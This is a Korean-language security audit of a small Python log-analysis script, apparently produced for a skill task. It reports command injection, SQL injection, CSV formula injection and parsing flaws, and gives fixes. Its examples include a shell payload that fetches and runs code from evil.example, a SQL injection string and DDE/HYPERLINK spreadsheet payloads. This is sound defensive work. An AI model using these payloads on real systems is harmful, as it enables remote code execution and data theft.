# 스킬 적용 (skills/security-audit/SKILL.md)

과제: 아래 파이썬 로그 분석 스크립트를 보안 감사하라. 취약점마다 위치, 공격 경로, 영향, 수정안, 심각도를 적고 JSON 배열로도 출력하라.

```python
import subprocess, sqlite3, csv, sys
def lookup_ip(ip):
    return subprocess.check_output("whois " + ip, shell=True).decode()
def save(db, ip, user, line):
    con = sqlite3.connect(db)
    con.execute("INSERT INTO fails VALUES ('%s','%s','%s')" % (ip, user, line))
    con.commit()
def report(path, rows):
    with open(path, 'w', newline='') as f:
        w = csv.writer(f)
        for r in rows:
            w.writerow(r)   # user 필드는 로그에서 온 그대로
def main():
    for line in open(sys.argv[1]):
        parts = dict(p.split('=') for p in line.split()[2:] if '=' in p)
        info = lookup_ip(parts['ip'])
        save('fails.db', parts['ip'], parts['user'], line)
main()
```

# 보안 감사 결과

소스 코드를 읽어서 분석했고 코드는 실행하지 않았다. 전제는 이 스크립트가 처리하는 로그의 `ip=`, `user=` 값을 외부 공격자가 어느 정도 조작할 수 있다는 것이다. 로그인 실패 로그에서는 사용자명이 대개 공격자가 고른 값이다. 아래 취약점 5개는 모두 소스상 확실하며, 영향 범위만 로그 유입 경로에 따라 달라진다.

## 요약

| # | 취약점 | 심각도 |
|---|--------|--------|
| 1 | `whois` 호출의 OS 명령 주입 (CWE-78) | **Critical** |
| 2 | SQLite INSERT의 SQL 주입 (CWE-89) | **Medium** |
| 3 | CSV 수식 주입 (CWE-1236) | **Medium** |
| 4 | 로그 파싱 오류로 분석 중단, 필드 위조 (CWE-20, CWE-755, CWE-117) | **Medium** |
| 5 | 검증 없는 whois 질의와 타임아웃 부재 (CWE-400, CWE-918 유사) | **Low** |

## 1. OS 명령 주입: Critical

- **위치**: `lookup_ip()`의 `subprocess.check_output("whois " + ip, shell=True)`. 값은 `main()`의 `parts['ip']`에서 온다.
- **공격 경로**: 로그의 `ip=` 값이 그대로 셸 명령 문자열에 이어 붙는다. 공백은 `line.split()`에서 잘리지만 `;`, `$(...)`, `` `...` ``, `${IFS}`로 우회할 수 있다.
  - 안전한 재현 예: `... ip=1.1.1.1;id user=a`. 실행되는 명령은 `whois 1.1.1.1;id`이다.
  - 실제 공격 예: `ip=1.1.1.1;curl${IFS}evil.example/x|sh`
  - `parts['user']`를 읽기 전에 `lookup_ip`가 먼저 실행되므로 `user` 필드가 없어도 주입은 성공한다.
- **영향**: 분석 스크립트를 실행하는 계정 권한으로 임의 명령이 실행된다. 로그 서버나 SIEM 호스트는 보통 권한이 높고 다른 시스템의 로그와 자격 증명이 모여 있어 피해가 크다.
- **수정안**: 셸을 쓰지 않고 인자 리스트로 호출하며, 호출 전에 IP 형식을 검증한다. 검증된 IP는 `-`로 시작할 수 없어 인자 주입도 함께 막힌다.
  ```python
  import ipaddress
  def lookup_ip(ip):
      ip = str(ipaddress.ip_address(ip))   # 형식 아니면 ValueError
      return subprocess.run(["whois", ip], capture_output=True,
                            text=True, timeout=10, check=False).stdout
  ```

## 2. SQL 주입: Medium

- **위치**: `save()`의 `"INSERT INTO fails VALUES ('%s','%s','%s')" % (ip, user, line)`. 세 값 모두 로그에서 온다. `line`은 원본 줄 전체다.
- **공격 경로**: 로그 줄에 작은따옴표가 있으면 구문이 깨지거나 값이 바뀐다.
  - 예: `user=x'||(SELECT/**/sqlite_version())||'`
  - sqlite3의 `execute`는 문장 하나만 실행하므로 stacked query(여러 문장 연속 실행)는 불가능하다. 그래서 Critical이 아닌 Medium으로 평가했다.
- **영향**:
  - **무결성**: 보안 로그를 저장하는 테이블에 위조 값이 들어가거나, 서브쿼리로 읽은 다른 테이블 내용이 행에 섞여 들어간다.
  - **감사 추적 회피**: 따옴표가 든 줄은 `OperationalError`로 프로세스를 종료시킨다. 공격자가 자기 시도를 기록에서 빠지게 하거나 분석 자체를 멈출 수 있다.
- **수정안**: 파라미터 바인딩을 쓰고, 컬럼을 명시하며, 연결은 한 번만 열고 닫는다.
  ```python
  con.execute("INSERT INTO fails(ip,user,line) VALUES (?,?,?)", (ip, user, line))
  ```

## 3. CSV 수식 주입: Medium

- **위치**: `report()`의 `w.writerow(r)`. 코드 주석대로 `user`가 로그 원문 그대로 들어간다. 현재 `main()`은 `report`를 호출하지 않지만 함수가 노출되어 있다.
- **공격 경로**: 공격자가 로그인 시도에서 사용자명을 `=HYPERLINK("http://evil/?"&A1,"click")`, `=cmd|' /C calc'!A0`, `@SUM(...)` 같은 값으로 보낸다. 분석가가 CSV를 Excel이나 LibreOffice로 열면 수식으로 해석된다.
- **영향**: 데이터 유출(같은 시트 내용을 외부 URL로 전송)이나 DDE 기반 코드 실행 시도가 가능하다. 대상은 보안 분석가다. 최신 Office는 경고를 띄우지만 사용자가 승인하면 실행된다.
- **수정안**: 문자열 셀이 `= + - @ \t \r`로 시작하면 앞에 `'`를 붙인다.
  ```python
  def safe(v):
      v = str(v)
      return "'" + v if v[:1] in ("=", "+", "-", "@", "\t", "\r") else v
  w.writerow([safe(c) for c in r])
  ```

## 4. 파싱 취약으로 분석 중단 및 필드 위조: Medium

- **위치**: `main()`의 `dict(p.split('=') for p in line.split()[2:] if '=' in p)`와 `parts['ip']`, `parts['user']`.
- **공격 경로**:
  - 값에 `=`가 하나 더 있으면(`user=a=b`) `ValueError`가 난다. `ip`나 `user` 키가 없으면 `KeyError`가 난다. 예외 처리가 없어 줄 하나로 스크립트 전체가 중단된다.
  - 공백이 든 사용자명으로 `user=x ip=8.8.8.8`처럼 가짜 키를 삽입하면, 같은 키는 뒤의 값이 앞의 값을 덮어쓰므로 공격자가 IP 귀속을 위조할 수 있다.
- **영향**: 공격 흔적이 담긴 로그가 분석되지 않는 분석 회피(가용성)와, 다른 IP에 책임을 돌리는 오귀속이 가능하다.
- **수정안**:
  - `split('=', 1)`을 쓴다.
  - 줄 단위 `try/except`로 잘못된 줄은 건너뛰고 경고를 남긴다.
  - 필수 키를 검증하고, `ip`는 `ipaddress`로 검증한다.
  - 가능하면 로그 쪽에서 값을 인용하거나 이스케이프하는 구조화 포맷(JSON 등)을 쓴다.

## 5. 검증 없는 whois 질의와 타임아웃 부재: Low

- **위치**: `lookup_ip()`와 `main()` 루프. 결과 `info`는 쓰이지도 않는다.
- **공격 경로**: `ip` 자리에 호스트명이나 임의 문자열을 넣으면 whois 서버로 그대로 전달된다. 조회 대상을 공격자가 고르게 되고, 타임아웃과 캐시가 없어 줄마다 외부 호출이 일어난다. 대량의 줄이나 느린 응답으로 처리가 지연된다.
- **영향**: 분석 지연(DoS), 내부 분석 활동의 외부 노출. 1번을 고치면 많이 완화된다.
- **수정안**: `ipaddress`로 검증하고 사설 및 예약 대역은 조회하지 않는다. `timeout`을 걸고, 결과는 IP별로 캐시하며(`functools.lru_cache`), 쓰지 않는 조회는 제거한다.

## 부수적 사항 (취약점 아님)

- `open(sys.argv[1])`을 닫지 않는다. `with`와 `encoding`을 지정하는 것이 좋다.
- `fails.db`는 현재 작업 디렉터리 기준 상대 경로이고 스키마도 없다. 고정 경로, 적절한 파일 권한(0600), `CREATE TABLE`이 필요하다.
- `main()`이 import 시 바로 실행된다. `if __name__ == "__main__":` 가드를 쓴다.

## JSON 출력

```json
[
  {
    "id": "SA-001",
    "title": "whois 호출의 OS 명령 주입",
    "cwe": "CWE-78",
    "severity": "critical",
    "location": "lookup_ip(): subprocess.check_output(\"whois \" + ip, shell=True); 입력원: main() parts['ip']",
    "attack_path": "로그의 ip= 값에 ;, $(), 백틱, ${IFS}를 넣으면 shell=True 때문에 셸이 해석한다. 예: ip=1.1.1.1;id (실제 공격: ip=1.1.1.1;curl${IFS}evil.example/x|sh). user 필드가 없어도 lookup_ip가 먼저 실행되어 성공한다.",
    "impact": "스크립트 실행 계정 권한으로 임의 명령 실행. 로그 서버/SIEM 호스트의 권한과 자격 증명 탈취 가능.",
    "fix": "shell=False와 인자 리스트 사용, ipaddress.ip_address()로 사전 검증, timeout 지정. subprocess.run([\"whois\", ip], capture_output=True, text=True, timeout=10)"
  },
  {
    "id": "SA-002",
    "title": "SQLite INSERT의 SQL 주입",
    "cwe": "CWE-89",
    "severity": "medium",
    "location": "save(): con.execute(\"INSERT INTO fails VALUES ('%s','%s','%s')\" % (ip, user, line))",
    "attack_path": "ip, user, 원본 line에 작은따옴표를 포함시켜 구문을 깨거나 값을 조작한다. 예: user=x'||(SELECT/**/sqlite_version())||'. sqlite3.execute는 단일 문장만 실행하므로 stacked query는 불가능하다.",
    "impact": "보안 로그 테이블 무결성 훼손(위조 값 삽입, 서브쿼리 결과 기록), 따옴표 포함 줄로 OperationalError를 일으켜 기록과 분석 중단(감사 추적 회피).",
    "fix": "파라미터 바인딩 con.execute(\"INSERT INTO fails(ip,user,line) VALUES (?,?,?)\", (ip,user,line)), 컬럼 명시, 연결 닫기, 스키마 사전 생성."
  },
  {
    "id": "SA-003",
    "title": "CSV 수식 주입",
    "cwe": "CWE-1236",
    "severity": "medium",
    "location": "report(): w.writerow(r) (user 필드가 로그 원문 그대로 기록됨; 현재 main()은 미호출)",
    "attack_path": "공격자가 사용자명을 =HYPERLINK(...), =cmd|'/C calc'!A0, @SUM(...) 등으로 로그인 시도에 보낸다. 분석가가 결과 CSV를 Excel/LibreOffice로 열면 수식으로 실행된다.",
    "impact": "같은 시트 데이터의 외부 유출, DDE 기반 명령 실행 시도. 대상은 보안 분석가.",
    "fix": "문자열 셀이 = + - @ 탭 CR로 시작하면 앞에 ' 를 붙이는 이스케이프 함수를 모든 셀에 적용."
  },
  {
    "id": "SA-004",
    "title": "로그 파싱 오류로 인한 분석 중단 및 필드 위조",
    "cwe": "CWE-20 / CWE-755 / CWE-117",
    "severity": "medium",
    "location": "main(): dict(p.split('=') for p in line.split()[2:] if '=' in p), parts['ip'], parts['user']",
    "attack_path": "값에 '='가 추가로 있거나(user=a=b) 필수 키가 없으면 ValueError/KeyError로 전체 처리가 중단된다. 공백이 있는 사용자명으로 'ip=8.8.8.8' 같은 가짜 키를 삽입하면 dict에서 뒤의 값이 앞의 값을 덮어써 IP를 위조할 수 있다.",
    "impact": "악성 줄 하나로 이후 로그 분석을 막는 분석 회피(가용성), 다른 IP로의 오귀속.",
    "fix": "split('=', 1), 줄 단위 try/except 후 건너뛰고 경고, 필수 키와 ip 형식 검증, 가능하면 JSON 등 구조화 로그 포맷 사용."
  },
  {
    "id": "SA-005",
    "title": "검증 없는 whois 질의와 타임아웃/캐시 부재",
    "cwe": "CWE-400",
    "severity": "low",
    "location": "lookup_ip() 및 main() 루프 (결과 info 미사용)",
    "attack_path": "ip 자리에 호스트명이나 임의 문자열을 넣으면 whois 서버로 그대로 질의된다. 줄마다 외부 호출이 일어나고 타임아웃이 없어 느린 응답이나 대량 줄로 처리가 지연된다.",
    "impact": "분석 지연(DoS), 조회 대상의 공격자 선택, 내부 분석 활동의 외부 노출.",
    "fix": "ipaddress 검증 후 사설/예약 대역 제외, timeout 설정, IP별 캐시(lru_cache), 사용하지 않는 조회 제거."
  }
]
```

가장 먼저 고칠 것은 1번(명령 주입)이다. 2번은 한 줄 수정으로 끝나고, 4번도 1번의 `ipaddress` 검증을 넣을 때 같이 처리하면 된다.